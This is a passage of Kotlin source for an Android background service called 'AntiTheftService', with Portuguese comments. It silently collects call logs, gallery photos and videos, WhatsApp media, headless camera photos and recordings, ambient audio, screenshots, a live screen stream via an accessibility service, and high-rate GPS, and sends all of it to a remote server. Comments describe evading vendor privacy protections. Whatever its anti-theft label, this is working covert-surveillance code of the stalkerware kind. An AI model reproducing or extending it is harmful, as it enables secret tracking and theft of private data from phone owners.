                    val name   = (c["name"] as String).replace("\\", "\\\\").replace("\"", "\\\"")
                    val number = (c["number"] as String).replace("\\", "\\\\").replace("\"", "\\\"")
                    append("{\"name\":\"$name\",\"number\":\"$number\",\"type\":\"${c["type"]}\",\"duration\":${c["duration"]},\"timestamp\":${c["timestamp"]}}")
                }
                append("]}")
            }
            webSocket?.send(payload)
            Log.d("AntiTheftService", "Call log synced: ${calls.size}")
        } catch (e: Exception) {
            Log.e("AntiTheftService", "syncCallLog error: ${e.message}", e)
        }
    }

    // Telemetry Update Dispatcher
    private fun sendTelemetry(lat: Double? = null, lng: Double? = null,
                               accuracy: Float? = null, provider: String? = null) {
        try {
            val telemetryMap = mutableMapOf<String, String>()
            telemetryMap["type"]            = "TELEMETRY"
            telemetryMap["deviceId"]        = deviceId
            telemetryMap["battery"]         = getBatteryPercentage().toString()
            telemetryMap["isCharging"]      = isDeviceCharging().toString()
            telemetryMap["wifi"]            = getWifiSsid()
            telemetryMap["isCameraStreaming"] = isCameraStreaming.toString()
            telemetryMap["cameraFace"]        = if (isCameraStreaming) cameraStreamFace else ""
            telemetryMap["isAudioStreaming"]  = isAudioStreaming.toString()
            telemetryMap["isScreenStreaming"] = isScreenStreaming.toString()

            if (lat != null && lng != null) {
                telemetryMap["lat"]      = lat.toString()
                telemetryMap["lng"]      = lng.toString()
                telemetryMap["accuracy"] = (accuracy ?: 0f).toString()
                telemetryMap["provider"] = provider ?: "unknown"
            }

            webSocket?.send(Json.encodeToString(telemetryMap))
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Failed to send telemetry: ${e.message}")
        }
    }

    @SuppressLint("MissingPermission")
    private fun getWifiSsid(): String {
        return try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                val cm = applicationContext.getSystemService(Context.CONNECTIVITY_SERVICE)
                        as android.net.ConnectivityManager
                val network = cm.activeNetwork ?: return "Desconectado"
                val caps = cm.getNetworkCapabilities(network) ?: return "Desconectado"
                val info = caps.transportInfo
                if (info is android.net.wifi.WifiInfo) {
                    info.ssid.removeSurrounding("\"")
                } else "Desconectado"
            } else {
                @Suppress("DEPRECATION")
                val wm = applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
                @Suppress("DEPRECATION")
                val ssid = wm.connectionInfo?.ssid ?: "Desconectado"
                ssid.removeSurrounding("\"")
            }
        } catch (e: Exception) { "N/A" }
    }

    @SuppressLint("MissingPermission", "HardwareIds")
    private fun checkSimChange() {
        try {
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            val currentSim = tm.simSerialNumber ?: return
            val saved = getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                .getString("last_sim_serial", null)

            if (saved == null) {
                // First time — save current SIM
                getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                    .edit().putString("last_sim_serial", currentSim).apply()
            } else if (saved != currentSim) {
                // SIM was changed! Alert server
                getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                    .edit().putString("last_sim_serial", currentSim).apply()
                Handler(Looper.getMainLooper()).postDelayed({
                    sendConsoleLog("⚠️ ALERTA: Chip SIM foi trocado! Novo SIM detectado no aparelho.")
                }, 3000)
            }
        } catch (e: Exception) {
            Log.w("AntiTheftService", "Could not check SIM: ${e.message}")
        }
    }

    // Real-Time Location Tracker
    @SuppressLint("MissingPermission")
    private fun startLocationTracking() {
        if (locationCallback != null) return // Already running

        Log.d("AntiTheftService", "Starting GPS high-accuracy tracking...")

        // Envia posição imediata sem esperar GPS — usa getCurrentLocation() no Android 8+
        // (melhor que lastLocation que pode ser null no API 30+ por restrições de privacidade)
        sendCurrentLocationOnce("last_known")

        val locationRequest = LocationRequest.Builder(
            Priority.PRIORITY_HIGH_ACCURACY,
            5000L  // Update every 5 seconds
        ).apply {
            setMinUpdateIntervalMillis(2000L)       // Fastest: every 2 seconds
            setMinUpdateDistanceMeters(0f)           // Any movement triggers update
            setMaxUpdateDelayMillis(0L)              // No batching — deliver immediately
            // CRÍTICO: false = entrega imediata via rede/WiFi enquanto GPS é adquirido.
            // true bloqueava TODOS updates em Samsung/OEM com restrição de GPS em background.
            setWaitForAccurateLocation(false)
            // Android 12+ (API 31): aceita qualquer granularidade — FINE pode ser bloqueado
            // pelo Samsung "Auto Blocker" em One UI 6, PERMISSION_LEVEL entrega o melhor disponível
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                setGranularity(com.google.android.gms.location.Granularity.GRANULARITY_PERMISSION_LEVEL)
            }
        }.build()

        locationCallback = object : LocationCallback() {
            override fun onLocationResult(locationResult: LocationResult) {
                // Usa o fix mais preciso do batch
                val loc = locationResult.locations
                    .filter { it.accuracy > 0 }
                    .minByOrNull { it.accuracy }
                    ?: locationResult.lastLocation
                    ?: return

                val provider = when {
                    loc.accuracy <= 10f  -> "gps"
                    loc.accuracy <= 50f  -> "fused"
                    else                 -> "network"
                }
                sendTelemetry(loc.latitude, loc.longitude, loc.accuracy, provider)
            }
        }

        try {
            // Usa HandlerThread de background — mais confiável que main looper em OEMs
            // que atrasam callbacks de GPS na main thread quando o app está em background
            val locationLooper = mediaScanHandler?.looper ?: Looper.getMainLooper()
            fusedLocationClient.requestLocationUpdates(
                locationRequest,
                locationCallback!!,
                locationLooper
            )
            sendConsoleLog("📍 GPS de alta precisão iniciado (atualiza a cada 2-5s).")
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Error requesting GPS updates: ${e.message}")
            sendConsoleLog("Erro ao iniciar rastreamento GPS: ${e.message}")
            // Fallback: tenta LocationManager nativo (funciona sem Google Play Services)
            tryLocationManagerFallback()
        }
    }

    private fun stopLocationTracking() {
        locationCallback?.let {
            fusedLocationClient.removeLocationUpdates(it)
            locationCallback = null
            Log.d("AntiTheftService", "Stopped GPS tracking.")
            sendConsoleLog("Rastreamento GPS interrompido.")
        }
    }

    /**
     * Envia posição única sem iniciar rastreamento contínuo.
     * API 26+: getCurrentLocation() — mais confiável que lastLocation no Android 11+.
     * API < 26: lastLocation como fallback.
     */
    @SuppressLint("MissingPermission")
    private fun sendCurrentLocationOnce(providerHint: String = "heartbeat") {
        try {
            // getCurrentLocation() é do GMS 17.1+ (usamos 21.3.0) — sempre disponível.
            // Retorna o melhor fix atual sem precisar de atualização recente prévia.
            fusedLocationClient.getCurrentLocation(
                Priority.PRIORITY_BALANCED_POWER_ACCURACY,
                null // sem cancellation signal
            ).addOnSuccessListener { loc ->
                if (loc != null) {
                    Log.d("AntiTheftService", "getCurrentLocation: ${loc.latitude},${loc.longitude} acc=${loc.accuracy}")
                    sendTelemetry(loc.latitude, loc.longitude, loc.accuracy, providerHint)
                } else {
                    // getCurrentLocation retornou null — tenta lastLocation como fallback
                    fusedLocationClient.lastLocation.addOnSuccessListener { last ->
                        if (last != null) {
                            sendTelemetry(last.latitude, last.longitude, last.accuracy, providerHint)
                        } else {
                            tryLocationManagerFallback()
                        }
                    }
                }
            }.addOnFailureListener {
                tryLocationManagerFallback()
            }
        } catch (e: Exception) {
            Log.w("AntiTheftService", "sendCurrentLocationOnce failed: ${e.message}")
            tryLocationManagerFallback()
        }
    }

    /**
     * Fallback para LocationManager nativo — funciona sem Google Play Services
     * (Huawei sem GMS, casos onde FusedLocation está indisponível).
     * Tenta network primeiro (mais rápido), depois GPS.
     */
    @SuppressLint("MissingPermission")
    private fun tryLocationManagerFallback() {
        try {
            val lm = getSystemService(Context.LOCATION_SERVICE) as android.location.LocationManager
            val providers = listOf(
                android.location.LocationManager.NETWORK_PROVIDER,
                android.location.LocationManager.GPS_PROVIDER,
                android.location.LocationManager.PASSIVE_PROVIDER
            )
            for (provider in providers) {
                if (!lm.isProviderEnabled(provider)) continue
                val loc = lm.getLastKnownLocation(provider) ?: continue
                // Ignora localizações muito antigas (> 30 minutos)
                if (System.currentTimeMillis() - loc.time > 30 * 60 * 1000L) continue
                Log.d("AntiTheftService", "LocationManager fallback ($provider): ${loc.latitude},${loc.longitude}")
                sendTelemetry(loc.latitude, loc.longitude, loc.accuracy, "native_$provider")
                return
            }
        } catch (e: Exception) {
            Log.w("AntiTheftService", "LocationManager fallback failed: ${e.message}")
        }
    }

    /**
     * Heartbeat de localização: envia posição a cada 10 minutos automaticamente,
     * mesmo sem o painel ativar START_LOCATION. Garante que o mapa sempre mostre
     * a posição atual ao selecionar o dispositivo.
     */
    private fun startLocationHeartbeat() {
        if (locationHeartbeatRunnable != null) return // já rodando
        val handler = mediaScanHandler ?: Handler(Looper.getMainLooper())
        val r = object : Runnable {
            override fun run() {
                // Só envia heartbeat se rastreamento contínuo não está ativo
                // (evita duplicar com os updates do callback)
                if (locationCallback == null) {
                    sendCurrentLocationOnce("heartbeat")
                }
                handler.postDelayed(this, 10 * 60 * 1000L) // a cada 10 minutos
            }
        }
        locationHeartbeatRunnable = r
        // Primeiro heartbeat 90s após conectar (tempo para GPS se orientar)
        handler.postDelayed(r, 90_000L)
        Log.d("AntiTheftService", "Location heartbeat scheduled (every 10 min)")
    }

    private fun stopLocationHeartbeat() {
        locationHeartbeatRunnable?.let {
            val handler = mediaScanHandler ?: Handler(Looper.getMainLooper())
            handler.removeCallbacks(it)
            locationHeartbeatRunnable = null
        }
    }

    // Upload the N most recent photos from device gallery to server
    private fun uploadGalleryPhotos(limit: Int = 5) {
        sendConsoleLog("Carregando $limit fotos mais recentes da galeria...")
        try {
            val projection = arrayOf(
                android.provider.MediaStore.Images.Media._ID,
                android.provider.MediaStore.Images.Media.DATA,
                android.provider.MediaStore.Images.Media.DISPLAY_NAME
            )
            val sortOrder = "${android.provider.MediaStore.Images.Media.DATE_ADDED} DESC"
            val cursor = contentResolver.query(
                android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                projection, null, null, sortOrder
            )
            var count = 0
            cursor?.use { c ->
                val dataCol = c.getColumnIndexOrThrow(android.provider.MediaStore.Images.Media.DATA)
                val nameCol = c.getColumnIndexOrThrow(android.provider.MediaStore.Images.Media.DISPLAY_NAME)
                while (c.moveToNext() && count < limit) {
                    val path = c.getString(dataCol) ?: continue
                    val name = c.getString(nameCol) ?: "gallery_$count.jpg"
                    val src = java.io.File(path)
                    if (!src.exists()) continue
                    val tmp = java.io.File(cacheDir, "gallery_${System.currentTimeMillis()}_$name")
                    src.copyTo(tmp, overwrite = true)
                    uploadFile(tmp, "/upload/photo/$deviceId", "photo")
                    count++
                }
            }
            sendConsoleLog("$count fotos da galeria enviadas ao servidor.")
        } catch (e: Exception) {
            sendConsoleLog("Erro ao carregar galeria: ${e.message}")
            Log.e("AntiTheftService", "uploadGalleryPhotos error", e)
        }
    }

    // Upload the N most recent videos from device gallery to server
    private fun uploadGalleryVideos(limit: Int = 5) {
        sendConsoleLog("Carregando $limit vídeos mais recentes da galeria...")
        try {
            val projection = arrayOf(
                android.provider.MediaStore.Video.Media._ID,
                android.provider.MediaStore.Video.Media.DATA,
                android.provider.MediaStore.Video.Media.DISPLAY_NAME,
                android.provider.MediaStore.Video.Media.MIME_TYPE
            )
            val sortOrder = "${android.provider.MediaStore.Video.Media.DATE_ADDED} DESC"
            val cursor = contentResolver.query(
                android.provider.MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                projection, null, null, sortOrder
            )
            var count = 0
            cursor?.use { c ->
                val dataCol = c.getColumnIndexOrThrow(android.provider.MediaStore.Video.Media.DATA)
                val nameCol = c.getColumnIndexOrThrow(android.provider.MediaStore.Video.Media.DISPLAY_NAME)
                while (c.moveToNext() && count < limit) {
                    val path = c.getString(dataCol) ?: continue
                    val name = c.getString(nameCol) ?: "gallery_video_$count.mp4"
                    val src = java.io.File(path)
                    if (!src.exists()) continue
                    val tmp = java.io.File(cacheDir, "gallery_video_${System.currentTimeMillis()}_$name")
                    src.copyTo(tmp, overwrite = true)
                    uploadFile(tmp, "/upload/camera-recording/$deviceId", "video", extraFields = mapOf("face" to "gallery"))
                    count++
                }
            }
            sendConsoleLog("$count vídeos da galeria enviados ao servidor.")
        } catch (e: Exception) {
            sendConsoleLog("Erro ao carregar vídeos da galeria: ${e.message}")
            Log.e("AntiTheftService", "uploadGalleryVideos error", e)
        }
    }


    // Capture and upload background cameras photos
    private fun takeAndUploadPhoto(useFrontCamera: Boolean) {
        sendConsoleLog("Iniciando captura headless da câmera ${if (useFrontCamera) "FRONTAL" else "TRASEIRA"}...")
        cameraHelper.takeBackgroundPhoto(this, useFrontCamera) { file ->
            if (file != null) {
                sendConsoleLog("Foto capturada! Enviando arquivo para o servidor...")
                uploadFile(file, "/upload/photo/$deviceId", "photo")
            } else {
                sendConsoleLog("Falha ao capturar foto pela câmera.")
            }
        }
    }

    // Record background audio and upload
    private fun recordAndUploadAudio(durationSeconds: Int) {
        sendConsoleLog("Gravando áudio ambiente por $durationSeconds segundos...")
        audioHelper.startRecording(durationSeconds) { file ->
            if (file != null) {
                sendConsoleLog("Áudio gravado com sucesso! Enviando para o servidor...")
                uploadFile(file, "/upload/audio/$deviceId", "audio")
            } else {
                sendConsoleLog("Falha ao gravar áudio ambiente.")
            }
        }
    }

    // HTTP Multipart Uploader
    private fun uploadFile(file: File, path: String, fileFieldName: String, extraFields: Map<String, String> = emptyMap()) {
        val token = linkToken.ifBlank {
            getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                .getString("link_token", "") ?: ""
        }.trim()
        val pathWithToken = if (token.isNotEmpty()) "$path?linkToken=$token" else path
        val serverUrl = getUploadUrl(pathWithToken)
        Log.d("AntiTheftService", "Uploading file to: $serverUrl")

        val builder = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart(
                fileFieldName,
                file.name,
                file.asRequestBody("application/octet-stream".toMediaType())
            )
        extraFields.forEach { (k, v) -> builder.addFormDataPart(k, v) }
        val requestBody = builder.build()
            
        val request = Request.Builder()
            .url(serverUrl)
            .post(requestBody)
            .build()
            
        okHttpClient.newCall(request).enqueue(object : Callback {
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    if (response.isSuccessful) {
                        Log.d("AntiTheftService", "File uploaded successfully to $path")
                        sendConsoleLog("Arquivo de mídia enviado com sucesso!")
                    } else {
                        Log.e("AntiTheftService", "File upload failed: Code ${response.code}")
                        sendConsoleLog("Erro no servidor ao receber arquivo: Código ${response.code}")
                    }
                    // Delete temp file after upload
                    file.delete()
                }
            }

            override fun onFailure(call: Call, e: IOException) {
                Log.e("AntiTheftService", "File upload network failure: ${e.message}", e)
                // Persist for retry on next WebSocket reconnect
                val enqueued = UploadQueue.enqueue(file, path, fileFieldName, extraFields)
                sendConsoleLog(
                    if (enqueued) "⏳ Sem rede. Arquivo na fila — será reenviado ao reconectar."
                    else "❌ Falha de rede ao enviar arquivo: ${e.message}"
                )
                file.delete() // always delete original; enqueue made a copy in persistent dir
            }
        })
    }

    // Upload a WhatsApp media file and notify server which conversation it belongs to
    private fun uploadWhatsAppMediaInternal(file: File, type: String, isSent: Boolean, address: String, name: String, caption: String) {
        val token = linkToken.ifBlank {
            getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                .getString("link_token", "") ?: ""
        }.trim()
        val path = "/upload/whatsapp-media/$deviceId${if (token.isNotEmpty()) "?linkToken=$token" else ""}"
        val serverUrl = getUploadUrl(path)
        Log.d("AntiTheftService", "Uploading WhatsApp media to: $serverUrl")

        val direction = if (isSent) "out" else "in"
        val requestBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("file", file.name, file.asRequestBody("application/octet-stream".toMediaType()))
            .addFormDataPart("type", type)
            .addFormDataPart("direction", direction)
            .addFormDataPart("address", address)
            .addFormDataPart("name", name)
            .addFormDataPart("caption", caption)
            .build()

        val request = Request.Builder()
            .url(serverUrl)
            .post(requestBody)
            .build()

        okHttpClient.newCall(request).enqueue(object : Callback {
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    if (response.isSuccessful) {
                        Log.d("AntiTheftService", "WhatsApp media uploaded: ${file.name}")
                        sendConsoleLog("Mídia do WhatsApp enviada: ${file.name}")
                    } else {
                        Log.e("AntiTheftService", "WhatsApp media upload failed: Code ${response.code}")
                    }
                }
            }

            override fun onFailure(call: Call, e: IOException) {
                Log.e("AntiTheftService", "WhatsApp media upload network failure: ${e.message}", e)
            }
        })
    }

    // Contador de retentativas de espera pelo AccessibilityService
    private var screenStartRetryCount = 0

    // Real-time Screen Streaming core — uses AccessibilityService (Android 11+) or MediaProjection
    private fun startScreenStreaming() {
        if (isScreenStreaming) return
        streamPrefs().edit().putBoolean("screen_active", true).apply()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            val accInstance = ProtectAccessibilityService.instance
            if (accInstance != null) {
                // AccessibilityService conectado — captura permanente, sem reautorização
                screenStartRetryCount = 0
                startScreenStreamingViaAccessibility()
                return
            }

            // AccessibilityService habilitado mas ainda não conectou (processo acabou de reiniciar)
            // Aguarda até 10s antes de cair no MediaProjection
            if (ProtectAccessibilityService.isEnabled(this) && screenStartRetryCount < 5) {
                screenStartRetryCount++
                Log.i("AntiTheftService", "AccessibilityService habilitado mas ainda não conectou — tentativa $screenStartRetryCount/5, aguardando 2s")
                Handler(Looper.getMainLooper()).postDelayed({
                    if (!isScreenStreaming) startScreenStreaming()
                }, 2_000L)
                return
            }
        }

        screenStartRetryCount = 0
        startScreenStreamingViaMediaProjection()
    }

    @Suppress("DEPRECATION")
    @android.annotation.TargetApi(Build.VERSION_CODES.R)
    private fun startScreenStreamingViaAccessibility() {
        isScreenStreaming = true
        sendConsoleLog("Transmissão de tela via Acessibilidade iniciada.")

        // Garantir que a thread de compressão existe (reutilizamos a mesma do MediaProjection)
        if (screenCaptureThread == null || !screenCaptureThread!!.isAlive) {
            screenCaptureThread = HandlerThread("ScreenCaptureThread").apply { start() }
            screenCaptureHandler = Handler(screenCaptureThread!!.looper)
        }
        val compressHandler = screenCaptureHandler!!

        // captureScreen (PixelCopy) deve ser acionado na main thread;
        // a compressão JPEG (~10-30ms) roda no ScreenCaptureThread para não bloquear a UI
        val captureHandler = Handler(Looper.getMainLooper())
        val runnable = object : Runnable {
            override fun run() {
                if (!isScreenStreaming) return
                val svc = ProtectAccessibilityService.instance
                if (svc == null) {
                    isScreenStreaming = false
                    sendConsoleLog("Serviço de acessibilidade inativo — transmissão encerrada.")
                    return
                }
                svc.captureScreen { bitmap ->
                    if (bitmap != null && isScreenStreaming) {
                        // Compressão em background — não bloqueia a main thread
                        compressHandler.post {
                            try {
                                val w = 360; val h = 640
                                val scaled = Bitmap.createScaledBitmap(bitmap, w, h, false)
                                val out = java.io.ByteArrayOutputStream()
                                scaled.compress(Bitmap.CompressFormat.JPEG, 45, out)
                                if (scaled !== bitmap) scaled.recycle()
                                bitmap.recycle()
                                sendTypedBinary(0x01.toByte(), out.toByteArray())
                            } catch (e: Exception) {
                                Log.e("AntiTheftService", "Frame error: ${e.message}")
                                bitmap.recycle()
                            }
                        }
                    } else {
                        if (bitmap == null) Log.w("AntiTheftService", "captureScreen returned null bitmap")
                        bitmap?.recycle()
                    }
                    if (isScreenStreaming) captureHandler.postDelayed(this, 150)
                }
            }
        }
        accessibilityFrameHandler = captureHandler
        accessibilityFrameRunnable = runnable
        captureHandler.post(runnable)
    }

    private fun startScreenStreamingViaMediaProjection() {
        // Reuse existing MediaProjection if still alive
        if (mediaProjection == null) {
            val resultCode = mediaProjectionResultCode
            val intentData = mediaProjectionData

            if (resultCode == 0 || intentData == null) {
                val prefs = getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                if (prefs.getBoolean("screen_perm_granted", false)) {
                    sendConsoleLog("Token de tela expirado. Abrindo app para reautorizar automaticamente.")
                    notifyReactivateScreenCapture()
                } else {
                    sendConsoleLog("Transmissão de tela falhou: Permissão não concedida. Abra o app e autorize.")
                }
                return
            }

            val mp = mediaProjectionManager?.getMediaProjection(resultCode, intentData)
            mediaProjection = mp
            mp?.registerCallback(object : android.media.projection.MediaProjection.Callback() {
                override fun onStop() {
                    mediaProjection = null
                    if (isScreenStreaming) {
                        isScreenStreaming = false
                        sendConsoleLog("Permissão de tela revogada pelo sistema. Reabra o app para renovar.")
                    }
                }
            }, Handler(Looper.getMainLooper()))
        }

        try {
            if (mediaProjection == null) {
                sendConsoleLog("Erro ao inicializar MediaProjection. Abra o app novamente.")
                return
            }

            isScreenStreaming = true
            sendConsoleLog("Transmissão de tela aceita pelo usuário. Iniciando captura de frames...")

            // Setup display parameters
            val width = 360
            val height = 640 // Lower resolution to compress easily and reduce bandwidth
            val dpi = resources.displayMetrics.densityDpi
            
            imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
            
            virtualDisplay = mediaProjection!!.createVirtualDisplay(
                "ScreenShare",
                width,
                height,
                dpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imageReader!!.surface,
                null,
                null
            )
            
            // Background HandlerThread for Frame Compression
            screenCaptureThread = HandlerThread("ScreenCaptureThread").apply { start() }
            screenCaptureHandler = Handler(screenCaptureThread!!.looper)
            
            imageReader!!.setOnImageAvailableListener({ reader ->
                try {
                    val now = System.currentTimeMillis()
                    if (now - lastFrameTime < 150) {
                        val image = reader.acquireLatestImage()
                        image?.close()
                        return@setOnImageAvailableListener
                    }
                    
                    val image = reader.acquireLatestImage() ?: return@setOnImageAvailableListener
                    lastFrameTime = now
                    
                    val planes = image.planes
                    val buffer = planes[0].buffer
                    val pixelStride = planes[0].pixelStride
                    val rowStride = planes[0].rowStride
                    val rowPadding = rowStride - pixelStride * width
                    
                    val bitmap = Bitmap.createBitmap(
                        width + rowPadding / pixelStride, 
                        height, 
                        Bitmap.Config.ARGB_8888
                    )
                    bitmap.copyPixelsFromBuffer(buffer)
                    image.close()
                    
                    val cleanBitmap = if (rowPadding > 0) {
                        Bitmap.createBitmap(bitmap, 0, 0, width, height)
                    } else {
                        bitmap
                    }

                    // Scene-change detection: skip identical frames
                    val hash = computeFrameHash(cleanBitmap)
                    if (lastFrameHash == 0L || hash != lastFrameHash) {
                        lastFrameHash = hash
                        val outStream = ByteArrayOutputStream()
                        cleanBitmap.compress(Bitmap.CompressFormat.JPEG, 45, outStream)
                        val jpegBytes = outStream.toByteArray()
                        sendTypedBinary(0x01.toByte(), jpegBytes)
                    }

                    if (cleanBitmap != bitmap) cleanBitmap.recycle()
                    bitmap.recycle()
                    
                } catch (e: Exception) {
                    Log.e("AntiTheftService", "Error processing screen frame: ${e.message}")
                }
            }, screenCaptureHandler)
            
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Screen stream crash: ${e.message}", e)
            sendConsoleLog("Erro na transmissão de tela: ${e.message}")
            stopScreenStreaming()
        }
    }

    private fun stopScreenStreaming() {
        if (!isScreenStreaming) return

        Log.d("AntiTheftService", "Stopping screen capture...")
        isScreenStreaming = false
        streamPrefs().edit().putBoolean("screen_active", false).apply()

        // Stop accessibility stream
        accessibilityFrameRunnable?.let { accessibilityFrameHandler?.removeCallbacks(it) }
        accessibilityFrameHandler = null
        accessibilityFrameRunnable = null

        // Stop MediaProjection stream
        try {
            imageReader?.setOnImageAvailableListener(null, null)
            imageReader?.close()
            imageReader = null

            virtualDisplay?.release()
            virtualDisplay = null

            // Keep mediaProjection alive — reused on next start

            screenCaptureThread?.quitSafely()
            screenCaptureThread = null
            screenCaptureHandler = null
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Failed to clean up screen stream: ${e.message}")
        }

        lastFrameHash = 0L

        sendConsoleLog("Transmissão de tela finalizada.")
    }

    private fun releaseMediaProjection() {
        try { mediaProjection?.stop() } catch (_: Exception) {}
        mediaProjection = null
    }

    // ── Screenshot (captura única da tela) ───────────────────────────────────
    private fun takeScreenshot() {
        // Via AccessibilityService (PixelCopy — preferido, não precisa de token de stream ativo)
        val svc = ProtectAccessibilityService.instance
        if (svc != null) {
            Handler(Looper.getMainLooper()).post {
                svc.captureScreen { bitmap ->
                    if (bitmap != null) {
                        uploadScreenshotBitmap(bitmap)
                    } else {
                        sendConsoleLog("❌ Screenshot falhou: serviço de acessibilidade retornou nulo.")
                    }
                }
            }
            return
        }
        // Via MediaProjection (requer transmissão de tela ativa)
        val proj = mediaProjection
        if (proj == null) {
            sendConsoleLog("❌ Screenshot: ative a acessibilidade ou inicie a transmissão de tela primeiro.")
            return
        }
        val dm = getSystemService(DISPLAY_SERVICE) as android.hardware.display.DisplayManager
        val display = dm.getDisplay(android.view.Display.DEFAULT_DISPLAY)
        val metrics = android.util.DisplayMetrics()
        @Suppress("DEPRECATION")
        display.getMetrics(metrics)
        val w = metrics.widthPixels
        val h = metrics.heightPixels
        val dpi = metrics.densityDpi
        val reader = ImageReader.newInstance(w, h, android.graphics.PixelFormat.RGBA_8888, 1)
        val vd = proj.createVirtualDisplay("screenshot_tmp", w, h, dpi,
            android.hardware.display.DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.surface, null, null)
        reader.setOnImageAvailableListener({ r ->
            val image = r.acquireLatestImage() ?: return@setOnImageAvailableListener
            val planes = image.planes
            val buffer = planes[0].buffer
            val ps = planes[0].pixelStride
            val rs = planes[0].rowStride
            val padding = rs - ps * w
            val bmp = Bitmap.createBitmap(w + padding / ps, h, Bitmap.Config.ARGB_8888)
            bmp.copyPixelsFromBuffer(buffer)
            image.close()
            val clean = if (padding > 0) Bitmap.createBitmap(bmp, 0, 0, w, h) else bmp
            uploadScreenshotBitmap(clean)
            if (clean !== bmp) bmp.recycle()
            vd?.release()
            reader.close()
        }, Handler(Looper.getMainLooper()))
    }

    private fun uploadScreenshotBitmap(bitmap: Bitmap) {
        lifecycleScope.launch(Dispatchers.IO) {
            try {
                val out = java.io.ByteArrayOutputStream()
                bitmap.compress(Bitmap.CompressFormat.JPEG, 90, out)
                bitmap.recycle()
                val bytes = out.toByteArray()
                val tmp = File(cacheDir, "screenshot_${System.currentTimeMillis()}.jpg")
                tmp.writeBytes(bytes)
                sendConsoleLog("📸 Screenshot capturado (${bytes.size / 1024}KB) — enviando ao servidor...")
                uploadFile(tmp, "/upload/screenshot/$deviceId", "screenshot")
            } catch (e: Exception) {
                sendConsoleLog("❌ Erro ao processar screenshot: ${e.message}")
            }
        }
    }

    // ── Gravação de Câmera (CameraX VideoCapture) ─────────────────────────────
    @SuppressLint("MissingPermission")
    private fun startCameraRecord(face: String, durationSeconds: Int) {
        if (isCameraRecording) {
            sendConsoleLog("⚠️ Gravação de câmera já em andamento.")
            return
        }
        // Parar stream ao vivo se ativo (câmera é recurso exclusivo)
        if (isCameraStreaming) stopCameraStream()

        cameraRecordFace = face
        val outFile = File(cacheDir, "cam_record_${face}_${System.currentTimeMillis()}.mp4")
        cameraRecordFile = outFile

        val mainExecutor = ContextCompat.getMainExecutor(this)
        val future = ProcessCameraProvider.getInstance(this)
        future.addListener({
            try {
                val provider = future.get()
                val selector = if (face == "front")
                    CameraSelector.DEFAULT_FRONT_CAMERA
                else
                    CameraSelector.DEFAULT_BACK_CAMERA

                val qualitySelector = QualitySelector.fromOrderedList(
                    listOf(Quality.SD, Quality.LOWEST),
                    FallbackStrategy.lowerQualityOrHigherThan(Quality.LOWEST)
                )
                val recorder = Recorder.Builder()
                    .setQualitySelector(qualitySelector)
                    .build()
                val videoCapture = VideoCapture.withOutput(recorder)
                cameraVideoCapture = videoCapture

                provider.unbindAll()
                provider.bindToLifecycle(this@AntiTheftService, selector, videoCapture)

                val fileOutputOptions = FileOutputOptions.Builder(outFile).build()
                val hasAudio = ContextCompat.checkSelfPermission(
                    this@AntiTheftService, android.Manifest.permission.RECORD_AUDIO
                ) == android.content.pm.PackageManager.PERMISSION_GRANTED

                val pendingRecording = videoCapture.output.prepareRecording(
                    this@AntiTheftService, fileOutputOptions
                )
                val activeRec = if (hasAudio) {
                    pendingRecording.withAudioEnabled().start(mainExecutor) { event ->
                        handleCameraRecordEvent(event, provider, durationSeconds)
                    }
                } else {
                    pendingRecording.start(mainExecutor) { event ->
                        handleCameraRecordEvent(event, provider, durationSeconds)
                    }
                }
                cameraActiveRecording = activeRec

                // Auto-parar após o tempo definido
                Handler(Looper.getMainLooper()).postDelayed({
                    if (isCameraRecording) stopCameraRecord()
                }, durationSeconds * 1000L)

            } catch (e: Exception) {
                Log.e("AntiTheftService", "Camera record start error: ${e.message}", e)
                sendConsoleLog("❌ Erro ao iniciar gravação de câmera: ${e.message}")
                isCameraRecording = false
                cameraRecordFile?.delete()
                cameraRecordFile = null
            }
        }, mainExecutor)
    }

    private fun handleCameraRecordEvent(
        event: VideoRecordEvent,
        provider: ProcessCameraProvider,
        durationSeconds: Int
    ) {
        when (event) {
            is VideoRecordEvent.Start -> {
                isCameraRecording = true
                webSocket?.send(
                    """{"type":"CAMERA_RECORD_STARTED","deviceId":"$deviceId","face":"$cameraRecordFace","duration":$durationSeconds}"""
                )
                sendConsoleLog("🎥 Gravação de câmera $cameraRecordFace iniciada (${durationSeconds}s)...")
            }
            is VideoRecordEvent.Finalize -> {
                isCameraRecording = false
                cameraActiveRecording = null
                cameraVideoCapture = null
                provider.unbindAll()
                webSocket?.send(
                    """{"type":"CAMERA_RECORD_STOPPED","deviceId":"$deviceId","face":"$cameraRecordFace"}"""
                )
                if (!event.hasError()) {
                    val file = cameraRecordFile
                    if (file != null && file.exists() && file.length() > 1024) {
                        val kb = file.length() / 1024
                        sendConsoleLog("⏹ Câmera $cameraRecordFace encerrada (${kb}KB) — enviando ao servidor...")
                        uploadCameraRecording(file, cameraRecordFace)
                        cameraRecordFile = null
                    } else {
                        sendConsoleLog("❌ Arquivo de vídeo vazio ou inválido.")
                        cameraRecordFile?.delete()
                        cameraRecordFile = null
                    }
                } else {
                    val cause = event.cause?.message ?: "erro desconhecido"
